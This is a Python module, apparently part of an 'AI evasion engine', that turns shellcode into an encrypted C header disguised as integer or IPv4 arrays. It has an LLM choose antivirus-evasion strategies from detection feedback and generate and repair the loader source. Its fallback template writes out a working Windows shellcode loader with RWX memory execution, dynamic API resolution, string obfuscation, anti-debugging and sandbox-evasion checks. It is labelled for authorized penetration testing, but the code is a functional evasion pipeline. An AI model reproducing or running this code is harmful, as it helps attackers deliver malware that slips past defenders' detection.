"""M3 — AI 免杀引擎（Phase 1 实现：策略选择 + 载荷加密内嵌 + AI 生成/自修复 + 确定性兜底）。

职责分层（AI 职责边界，Phase 1 里程碑）：
  · 策略选择     ：AI 读 M1 PE 画像 + M5 检测反馈 → 变换策略 JSON（m3_prompts.STRATEGY_*）
  · 确定性变换   ：shellcode → payload_data.h（加密方案 raw/xor_inc/xor4 × 形态 dwords/ipv4），
                   密钥由 CSPRNG 程序生成后注入（AI 不经手密钥）
  · 源码生成     ：AI 依数据契约生成完整可编译 main.c（m3_prompts.LOADER_*）
  · 编译自修复   ：编译错误逐条回喂 AI 修复（掩日 Compiler 模式，m3_prompts.REPAIR_USER）
  · 确定性兜底   ：三路 AI 均不可用/反复失败时降级为模板参数化填充（掩日模式），
                   保证闭环收敛性（AI 全败时确定性降级设计的泛化）

实测坑固化：
  · thinking 块剥离/max_tokens≥1024 由 M7 客户端统一处理；
  · 生成类调用 max_tokens 需 ≥8192（源码 200+ 行），截断(stop_reason=max_tokens)重试一次；
  · AI 输出解析必须容错：JSON 用括号平衡扫描，源码取 ```c 围栏。
仅限授权渗透测试场景使用。
"""
from __future__ import annotations

import json
import random
import re
import secrets
import string
from dataclasses import dataclass, field, asdict
from pathlib import Path
from typing import Optional

from . import m3_prompts as P
from .m7_ai_sched import AIRouter, AIRequest, AllRoutesFailed

GEN_MAX_TOKENS = 8192
GEN_MAX_TOKENS_RETRY = 12288


def _truthy(v) -> bool:
    """宽松真值：true/1/yes/on（AI 常给字符串布尔）。"""
    if isinstance(v, str):
        return v.strip().lower() in ("1", "true", "yes", "on")
    return bool(v)


class EngineError(Exception):
    """M3 引擎级异常（AI 全链失败且无兜底路径可用时抛出）。"""


# ─────────────────────────────────────────────────────────────────────────────
# 变换策略（菜单受取值约束，全部可程序化校验）
# ─────────────────────────────────────────────────────────────────────────────
@dataclass
class TransformStrategy:
    encrypt: str = "raw"          # raw | xor_inc | xor4
    disguise: str = "dwords"     # dwords | ipv4
    api_resolve: str = "direct"   # direct | dynamic
    string_obf: bool = False
    junk_code: int = 0            # 0-3
    sleep_s: int = 0              # 0-5
    anti_debug: bool = False      # IsDebuggerPresent/CheckRemoteDebuggerPresent 命中即静默退出（m9）
    sandbox_avoid: bool = False   # 反沙箱指纹，≥2 信号命中才退出（m9）
    resource: Optional[dict] = None   # {"product","company","description","version"}
    rationale: str = ""

    # 首轮基线策略：raw 内嵌故意暴露面——ClamAV 对样例 0 检出，
    # 闭环必须有真实检出信号可迭代（yara DonutPicLoader_x64 规则命中）。
    @classmethod
    def baseline(cls) -> "TransformStrategy":
        return cls(encrypt="raw", disguise="dwords", api_resolve="direct",
                   string_obf=False, junk_code=0, sleep_s=0, resource=None,
                   rationale="基线探测轮：raw 内嵌测量检出暴露面，为 AI 迭代提供真实反馈")

    def sanitize(self) -> "TransformStrategy":
        if self.encrypt not in PayloadBuilder.ENCRYPTIONS:
            self.encrypt = "xor_inc"
        if self.disguise not in PayloadBuilder.DISGUISES:
            self.disguise = "dwords"
        if self.api_resolve not in ("direct", "dynamic"):
            self.api_resolve = "dynamic"
        self.string_obf = bool(self.string_obf)
        self.anti_debug = _truthy(self.anti_debug)
        self.sandbox_avoid = _truthy(self.sandbox_avoid)
        self.junk_code = max(0, min(3, int(self.junk_code)))
        self.sleep_s = max(0, min(5, int(self.sleep_s)))
        if self.resource is not None:
            if not isinstance(self.resource, dict):
                self.resource = None
            else:
                clean = {}
                for k in ("product", "company", "description", "version"):
                    v = str(self.resource.get(k, "") or "")
                    v = re.sub(r'[^ -~]', "", v)[:40].replace('"', "").replace("\\", "")
                    clean[k] = v
                clean["product"] = clean["product"] or "Utility Component"
                clean["company"] = clean["company"] or "Software Works"
                clean["description"] = clean["description"] or clean["product"] + " runtime helper"
                clean["version"] = clean["version"] or "1.0.0.0"
                self.resource = clean
        return self

    def differs(self, other: "TransformStrategy") -> bool:
        return (self.encrypt, self.disguise, self.api_resolve, self.string_obf,
                self.junk_code, self.sleep_s, self.anti_debug, self.sandbox_avoid,
                bool(self.resource)) != (
               other.encrypt, other.disguise, other.api_resolve, other.string_obf,
               other.junk_code, other.sleep_s, other.anti_debug, other.sandbox_avoid,
               bool(other.resource))

    def brief(self) -> dict:
        d = asdict(self)
        d.pop("rationale", None)
        return d

    def escalate(self, prev: "TransformStrategy") -> "TransformStrategy":
        """AI 策略与上一轮相同（未升级）时的确定性强制升级。

        动态规避阶梯：先加 anti_debug（行为面小、可被 m9 差分实证），
        prev 已带 anti_debug 时再叠加 sandbox_avoid（保守多信号指纹）。
        """
        ladder = ["raw", "xor_inc", "xor4"]
        i = ladder.index(self.encrypt) if self.encrypt in ladder else 0
        s = TransformStrategy(
            encrypt=ladder[min(i + 1, 2)],
            disguise="ipv4" if self.disguise == "dwords" else "dwords",
            api_resolve="dynamic",
            string_obf=True,
            junk_code=max(1, self.junk_code),
            sleep_s=self.sleep_s,
            anti_debug=True,
            sandbox_avoid=bool(prev.anti_debug) or bool(self.anti_debug) or bool(self.sandbox_avoid),
            resource=self.resource,
            rationale="确定性升级：AI 未改变策略，系统强制提升变换强度")
        return s


# ─────────────────────────────────────────────────────────────────────────────
# 确定性载荷变换：shellcode → payload_data.h（密钥 CSPRNG 生成）
# ─────────────────────────────────────────────────────────────────────────────
class PayloadBuilder:
    ENCRYPTIONS = ("raw", "xor_inc", "xor4")
    DISGUISES = ("dwords", "ipv4")

    def build(self, shellcode: bytes, strategy: TransformStrategy) -> dict:
        """生成 payload_data.h 文本与元数据；内建 C 语义解密回环校验。"""
        n = len(shellcode)
        k_inc = secrets.randbelow(256)
        k4 = [secrets.randbelow(256) for _ in range(4)]

        if strategy.encrypt == "raw":
            enc = bytearray(shellcode)
        elif strategy.encrypt == "xor_inc":
            enc = bytearray(b ^ ((k_inc + i) & 0xFF) for i, b in enumerate(shellcode))
        elif strategy.encrypt == "xor4":
            enc = bytearray(b ^ k4[i & 3] for i, b in enumerate(shellcode))
        else:
            raise ValueError(f"未知加密方案 {strategy.encrypt}")

        groups = (n + 3) // 4
        padded = enc + b"\x00" * (groups * 4 - n)

        lines = [
            "/* payload_data.h — avshield M2/M3 管线自动生成，请勿手工编辑 */",
            "/* 仅限授权渗透测试研究用途 */",
            "#ifndef PAYLOAD_DATA_H",
            "#define PAYLOAD_DATA_H",
            "",
            f"#define PD_TOTAL {n}u",
            f"#define PD_ENC_SCHEME {0 if strategy.encrypt == 'raw' else (1 if strategy.encrypt == 'xor_inc' else 2)}",
        ]
        if strategy.encrypt == "xor_inc":
            lines.append(f"#define PD_KEY0 {k_inc}")
        elif strategy.encrypt == "xor4":
            for j in range(4):
                lines.append(f"#define PD_KEY{j} {k4[j]}")

        if strategy.disguise == "dwords":
            words = [int.from_bytes(padded[i * 4:i * 4 + 4], "little") for i in range(groups)]
            lines += ["",
                      "/* 密文形态 1：dword 数组，小端 4 字节/dword；仅前 PD_TOTAL 字节有效 */",
                      "#define PD_FMT 1",
                      f"#define PD_COUNT {groups}",
                      "static const unsigned int PD_DATA[PD_COUNT] = {"]
            for i in range(0, groups, 8):
                lines.append("    " + " ".join(f"0x{w:08X}u," for w in words[i:i + 8]))
            lines.append("};")
        else:  # ipv4
            ips = [f"{padded[i*4]}.{padded[i*4+1]}.{padded[i*4+2]}.{padded[i*4+3]}" for i in range(groups)]
            lines += ["",
                      "/* 密文形态 2：IPv4 字符串数组；每串 a.b.c.d 顺序提供 4 个密文字节；",
                      "   仅前 PD_TOTAL 字节有效 */",
                      "#define PD_FMT 2",
                      f"#define PD_IPV4_COUNT {groups}",
                      'static const char *PD_IPV4[PD_IPV4_COUNT] = {']
            for i in range(0, groups, 6):
                lines.append("    " + " ".join(f'"{ip}",' for ip in ips[i:i + 6]))
            lines.append("};")

        lines += ["", "#endif", ""]
        header = "\n".join(lines)

        # 回环校验：按 C 语义从 header 元数据还原密文再解密，必须与 shellcode 一致
        back = self._simulate_decrypt(enc, strategy, k_inc, k4, n)
        if back != shellcode:
            raise EngineError("payload 回环校验失败：C 语义解密结果与原始 shellcode 不一致")

        return {"header": header, "meta": {
            "encrypt": strategy.encrypt, "disguise": strategy.disguise,
            "key_inc": k_inc, "key4": k4, "groups": groups, "size": n}}

    @staticmethod
    def _simulate_decrypt(enc: bytearray, strategy: TransformStrategy,
                          k_inc: int, k4: list, n: int) -> bytes:
        """模拟 loader C 代码的解密语义（用于构建期自检）。"""
        if strategy.encrypt == "raw":
            return bytes(enc[:n])
        if strategy.encrypt == "xor_inc":
            return bytes(enc[i] ^ ((k_inc + i) & 0xFF) for i in range(n))
        return bytes(enc[i] ^ k4[i & 3] for i in range(n))


# ─────────────────────────────────────────────────────────────────────────────
# AI 输出解析（容错）
# ─────────────────────────────────────────────────────────────────────────────
def extract_json(text: str) -> Optional[dict]:
    """从 AI 回复中提取第一个平衡的 JSON 对象。"""
    start = text.find("{")
    if start < 0:
        return None
    depth, in_str, esc = 0, False, False
    for i in range(start, len(text)):
        c = text[i]
        if in_str:
            if esc:
                esc = False
            elif c == "\\":
                esc = True
            elif c == '"':
                in_str = False
            continue
        if c == '"':
            in_str = True
        elif c == "{":
            depth += 1
        elif c == "}":
            depth -= 1
            if depth == 0:
                try:
                    return json.loads(text[start:i + 1])
                except json.JSONDecodeError:
                    return None
    return None


def extract_c_block(text: str) -> Optional[str]:
    """提取 AI 回复中的 C 源码：优先 ```c 围栏；退化取 #include 起至文末。"""
    m = re.search(r"```(?:c|C|cpp)?\s*\n(.*?)```", text, re.S)
    if m:
        src = m.group(1).strip()
    else:
        i = text.find("#include")
        if i < 0:
            return None
        j = text.rfind("}")
        src = text[i: j + 1 if j > i else len(text)].strip()
    if "#include" not in src or "main" not in src:
        return None
    return src


# ─────────────────────────────────────────────────────────────────────────────
# 迭代日志（JSONL，闭环全程审计留痕）
# ─────────────────────────────────────────────────────────────────────────────
class IterationLog:
    def __init__(self, path: str | Path, on_event=None):
        self.path = Path(path)
        self.on_event = on_event   # 可选回调 rec→None（CLI 进度展示用）

    def add(self, round_no: int, stage: str, **kw) -> None:
        rec = {"round": round_no, "stage": stage, **kw}
        with self.path.open("a", encoding="utf-8") as f:
            f.write(json.dumps(rec, ensure_ascii=False) + "\n")
        if self.on_event is not None:
            try:
                self.on_event(rec)
            except Exception:
                pass


# ─────────────────────────────────────────────────────────────────────────────
# AI 免杀引擎
# ─────────────────────────────────────────────────────────────────────────────
class AIEvasionEngine:
    """驱动 M7 三路客户端完成 策略→生成→自修复；确定性兜底保证收敛。"""

    def __init__(self, router: AIRouter, log: IterationLog, round_tag: str = ""):
        self.router = router
        self.log = log
        self.round_tag = round_tag
        self.calls = 0

    # ── 底层：走降级链请求 + 截断重试一次 ──
    def _ask(self, system: str, user: str, max_tokens: int) -> tuple[str, dict]:
        self.calls += 1
        messages = [{"role": "user", "content": user}]
        try:
            reply, events = self.router.ask(AIRequest(
                messages=messages, system=system, max_tokens=max_tokens, temperature=0.7))
        except AllRoutesFailed as e:
            raise EngineError(f"AI 全链失败: {e}") from e
        info = {"route": reply.route, "model": reply.model,
                "latency_s": round(reply.latency_s, 2),
                "stop_reason": reply.stop_reason, "had_thinking": reply.had_thinking}
        if reply.stop_reason == "max_tokens" and max_tokens < GEN_MAX_TOKENS_RETRY:
            self.log.add(0, "retry_truncated", **info, note="max_tokens 截断，提高上限重试一次")
            reply, events = self.router.ask(AIRequest(
                messages=messages, system=system,
                max_tokens=GEN_MAX_TOKENS_RETRY, temperature=0.7))
            info.update(route=reply.route, model=reply.model,
                        latency_s=round(reply.latency_s, 2), stop_reason=reply.stop_reason)
        return reply.text, info

    # ── 策略选择 ──
    def plan_strategy(self, pe_profile: str, sc_stats: dict,
                      prev_rounds: list, round_no: int, max_rounds: int,
                      ai_enabled: bool = True) -> tuple[TransformStrategy, dict]:
        if not ai_enabled:
            s = TransformStrategy.escalate(TransformStrategy(), TransformStrategy()) \
                if prev_rounds else TransformStrategy.baseline()
            self.log.add(round_no, "strategy", origin="deterministic",
                         strategy=s.brief(), note="AI 关闭：使用确定性策略阶梯")
            return s, {"origin": "deterministic"}

        user = P.STRATEGY_USER.format(
            pe_profile=pe_profile,
            sc_size=sc_stats["size"], sc_entropy=sc_stats["entropy"], sc_sha256=sc_stats["sha256"],
            round=round_no, max_rounds=max_rounds,
            history_block=P.build_history_block(prev_rounds))
        try:
            text, info = self._ask(P.STRATEGY_SYSTEM, user, 2048)
        except EngineError as e:
            self.log.add(round_no, "strategy", origin="deterministic", error=str(e)[:200])
            s = self._deterministic_strategy(prev_rounds)
            return s, {"origin": "deterministic", "error": str(e)[:200]}

        data = extract_json(text)
        if data is None:
            self.log.add(round_no, "strategy", origin="deterministic",
                         reply_excerpt=text[:200], note="AI 回复无 JSON，回退确定性策略")
            return self._deterministic_strategy(prev_rounds), {"origin": "deterministic"}

        s = TransformStrategy(
            encrypt=str(data.get("encrypt", "")),
            disguise=str(data.get("disguise", "")),
            api_resolve=str(data.get("api_resolve", "")),
            string_obf=bool(data.get("string_obf", False)),
            junk_code=int(data.get("junk_code", 0) or 0),
            sleep_s=int(data.get("sleep_s", 0) or 0),
            anti_debug=data.get("anti_debug", False),
            sandbox_avoid=data.get("sandbox_avoid", False),
            resource=data.get("resource") if isinstance(data.get("resource"), dict) else None,
            rationale=str(data.get("rationale", ""))[:200],
        ).sanitize()

        if prev_rounds:
            last = prev_rounds[-1].get("strategy")
            if last and not s.differs(TransformStrategy(**last)):
                # AI 未升级变换强度 → 强制确定性升级（保证迭代收敛）
                s = s.escalate(TransformStrategy(**last))
                self.log.add(round_no, "strategy", origin="ai+forced", **info,
                             strategy=s.brief(), rationale=s.rationale,
                             note="AI 策略与上一轮相同，系统强制升级")
                return s, {"origin": "ai+forced", **info}

        self.log.add(round_no, "strategy", origin="ai", **info, strategy=s.brief(),
                     rationale=s.rationale)
        return s, {"origin": "ai", **info}

    @staticmethod
    def _deterministic_strategy(prev_rounds: list) -> TransformStrategy:
        if not prev_rounds:
            return TransformStrategy.baseline()
        last = prev_rounds[-1].get("strategy") or {}
        return TransformStrategy.escalate(TransformStrategy(**last), TransformStrategy(**last))

    # ── loader 源码生成（AI，失败抛 EngineError 由上层兜底）──
    def generate_loader(self, strategy: TransformStrategy, round_no: int) -> tuple[str, dict]:
        user = P.LOADER_USER.format(strategy_json=json.dumps(
            {**strategy.brief(), "rationale": strategy.rationale}, ensure_ascii=False, indent=2))
        text, info = self._ask(P.LOADER_SYSTEM, user, GEN_MAX_TOKENS)
        src = extract_c_block(text)
        if src is None:
            raise EngineError(f"AI 未产出可解析 C 源码（reply 摘要: {text[:150]!r}）")
        self.log.add(round_no, "generate", **info, source_len=len(src.splitlines()))
        return src, info

    # ── 编译错误自修复（掩日 Compiler 模式）──
    def self_repair(self, source: str, errors: list, round_no: int) -> tuple[str, dict]:
        user = P.REPAIR_USER.format(
            errors_block="\n".join(f"  {i+1}. {e}" for i, e in enumerate(errors[:12])),
            prev_source=source)
        text, info = self._ask(P.LOADER_SYSTEM, user, GEN_MAX_TOKENS)
        src = extract_c_block(text)
        if src is None:
            raise EngineError(f"自修复未产出 C 源码（reply 摘要: {text[:150]!r}）")
        self.log.add(round_no, "repair", **info, source_len=len(src.splitlines()),
                     errors_fed=len(errors))
        return src, info

    # ── 确定性兜底模板（三路 AI 不可用/反复失败 → 掩日式模板参数化）──
    def fallback_loader(self, strategy: TransformStrategy, round_no: int,
                        reason: str) -> tuple[str, dict]:
        """确定性免杀模板：AI 路线失败/降级时的兜底渲染器（含 M9 守卫块）。"""
        src = self._render_fallback(strategy)
        self.log.add(round_no, "generate", origin="deterministic_template",
                     source_len=len(src.splitlines()), reason=reason[:200])
        return src, {"origin": "deterministic_template", "reason": reason[:200]}

    # ── 兜底模板渲染（随机标识符 + 契约全覆盖）──
    @staticmethod
    def _render_fallback(strategy: TransformStrategy) -> str:
        rng = random.SystemRandom()
        alpha = string.ascii_lowercase

        def rid(n=7):
            return "".join(rng.choice(alpha) for _ in range(n))

        names = {k: rid() for k in
                 ("img", "restore", "exec", "execfn", "octet", "va_t", "vp_t",
                  "sl_t", "rva", "rva2", "pv", "vp", "sl", "hmod", "gpa", "old",
                  "csum", "j1", "j2", "j3", "encarr", "dearr", "grd")}
        obf = strategy.string_obf
        kmask = secrets.randbelow(255) + 1

        # 敏感字符串的编码数组：obf 时逐字节 XOR kmask，否则明文（解密侧统一 XOR key，key=0x00 即恒等）
        dearr_key = f"0x{kmask:02X}" if obf else "0x00"

        def enc_str(s: str) -> str:
            raw = s.encode()
            if obf:
                return ", ".join(f"0x{b ^ kmask:02X}" for b in raw)
            return ", ".join(str(b) for b in raw)

        dll_arr, va_arr, sl_arr = enc_str("kernel32.dll"), enc_str("VirtualAlloc"), enc_str("Sleep")

        junk = []
        junk_names = []
        for i in range(strategy.junk_code):
            fn = names[f"j{i+1}"]
            junk_names.append(fn)
            junk.append(f"""
static unsigned int {fn}(const unsigned char *p, unsigned int m) {{
    unsigned int acc = 0x9E3779B9u;
    unsigned int q;
    for (q = 0; q < m; ++q) {{
        acc = (acc << 5) ^ (acc >> 27) ^ ((unsigned int)p[q] + {rng.randrange(1, 2**31)});
        acc ^= acc >> 16;
    }}
    return acc;
}}
""")

        api_block = ""
        exec_block = ""
        guard_block = ""
        if strategy.anti_debug or strategy.sandbox_avoid:
            checks = []
            gr = names["grd"]
            if strategy.anti_debug:
                checks.append(
                    "    if (IsDebuggerPresent()) return 1;\n"
                    "    { BOOL dbgf = FALSE;\n"
                    "      if (CheckRemoteDebuggerPresent(GetCurrentProcess(), &dbgf) && dbgf) return 1; }")
            if strategy.sandbox_avoid:
                checks.append(
                    "    { /* 反沙箱指纹：≥2 项命中才退出（保守阈值） */\n"
                    "      DWORD up = GetTickCount();\n"
                    "      SYSTEM_INFO sinfo; GetNativeSystemInfo(&sinfo);\n"
                    "      MEMORYSTATUSEX mst; mst.dwLength = sizeof(mst);\n"
                    "      ULARGE_INTEGER freet;\n"
                    "      unsigned int hits = 0;\n"
                    "      freet.QuadPart = 0;\n"
                    "      GlobalMemoryStatusEx(&mst);\n"
                    "      GetDiskFreeSpaceExA(\"C:\\\\\", NULL, &freet, NULL);\n"
                    "      if (up < 10u * 60u * 1000u) hits++;\n"
                    "      if (sinfo.dwNumberOfProcessors < 2) hits++;\n"
                    "      if (mst.ullTotalPhys < (DWORDLONG)2u * 1024u * 1024u * 1024u) hits++;\n"
                    "      if (freet.QuadPart < (LONGLONG)60u * 1024u * 1024u * 1024u) hits++;\n"
                    "      if (hits >= 2) return 1; }")
            guard_block = (
                f"static int {gr}(void) {{\n" + "\n".join(checks) + "\n    return 0;\n}\n")
        if strategy.api_resolve == "dynamic":
            api_block = f"""
typedef LPVOID (WINAPI *{names['va_t']})(LPVOID, SIZE_T, DWORD, DWORD);
typedef void   (WINAPI *{names['sl_t']})(DWORD);
static void {names['dearr']}(char *out, const unsigned char *src, unsigned int n) {{
    unsigned int q;
    for (q = 0; q < n; ++q) out[q] = (char)(src[q] ^ {dearr_key});
    out[n] = '\\0';
}}"""
            exec_block = f"""
static void {names['exec']}(void) {{
    char dn[16]; char an[16]; char sn[8];
    HMODULE hm; {names['va_t']} pva; {names['sl_t']} psl;
    {names['dearr']}(dn, (const unsigned char[]){{ {dll_arr} }}, {len("kernel32.dll")});
    {names['dearr']}(an, (const unsigned char[]){{ {va_arr} }}, {len("VirtualAlloc")});
    hm = GetModuleHandleA(dn);
    if (hm == NULL) return;
    pva = ({names['va_t']})GetProcAddress(hm, an);
    if (pva == NULL) return;
    {names['dearr']}(sn, (const unsigned char[]){{ {sl_arr} }}, {len("Sleep")});
    psl = ({names['sl_t']})GetProcAddress(hm, sn);
    if (psl != NULL) psl({strategy.sleep_s}u * 1000u);
    {{
        void *mem = pva(NULL, (SIZE_T)PD_TOTAL, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
        unsigned int q;
        if (mem == NULL) return;
        for (q = 0; q < PD_TOTAL; ++q) ((unsigned char *)mem)[q] = {names['img']}[q];
        ((void (*)(void))mem)();
    }}
}}"""
        else:
            sl_line = f"    Sleep({strategy.sleep_s}u * 1000u);\n" if strategy.sleep_s else ""
            exec_block = f"""
static void {names['exec']}(void) {{
    void *mem;
    unsigned int q;
{sl_line}    mem = VirtualAlloc(NULL, (SIZE_T)PD_TOTAL, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (mem == NULL) return;
    for (q = 0; q < PD_TOTAL; ++q) ((unsigned char *)mem)[q] = {names['img']}[q];
    ((void (*)(void))mem)();
}}"""

        if strategy.disguise == "ipv4":
            fmt_block = f"""
static unsigned char {names['octet']}(const char *s, int idx) {{
    int n = 0, seen = 0;
    while (*s) {{
        if (*s == '.') {{
            if (seen == idx) return (unsigned char)n;
            seen++; n = 0;
        }} else {{
            n = n * 10 + (*s - '0');
        }}
        s++;
    }}
    return (unsigned char)n;
}}"""
            src_expr = f"{names['octet']}(PD_IPV4[i >> 2], (int)(i & 3))"
        else:
            fmt_block = ""
            src_expr = f"(unsigned char)((PD_DATA[i >> 2] >> ((i & 3) * 8)) & 0xFF)"

        if strategy.encrypt == "xor4":
            dec_expr = ("(unsigned char)(e ^ (((i & 3) == 0) ? PD_KEY0 : "
                        "((i & 3) == 1) ? PD_KEY1 : ((i & 3) == 2) ? PD_KEY2 : PD_KEY3))")
        elif strategy.encrypt == "xor_inc":
            dec_expr = f"(unsigned char)(e ^ ((PD_KEY0 + i) & 0xFF))"
        else:
            dec_expr = "e"

        src = f"""/* main.c — avshield M3 确定性兜底模板渲染（仅限授权渗透测试研究）*/
#include <windows.h>
#include "payload_data.h"
{''.join(junk)}
static unsigned char {names['img']}[PD_TOTAL];
{api_block}
{fmt_block}
{guard_block}
static void {names['restore']}(void) {{
    unsigned int i;
    for (i = 0; i < PD_TOTAL; ++i) {{
        unsigned char e = {src_expr};
        {names['img']}[i] = {dec_expr};
    }}
}}
{exec_block}
int main(void) {{
{f'    if ({names["grd"]}()) return 0;   /* 守卫命中(≥1 调试/≥2 沙箱指纹): 静默退出，零行为面 */' if guard_block else ''}
    {names['restore']}();
    {names['exec']}();
    return 0;
}}
"""
        return src


# 保留旧接口名（Phase 0 cli 兼容引用）
LoaderPolicy = TransformStrategy
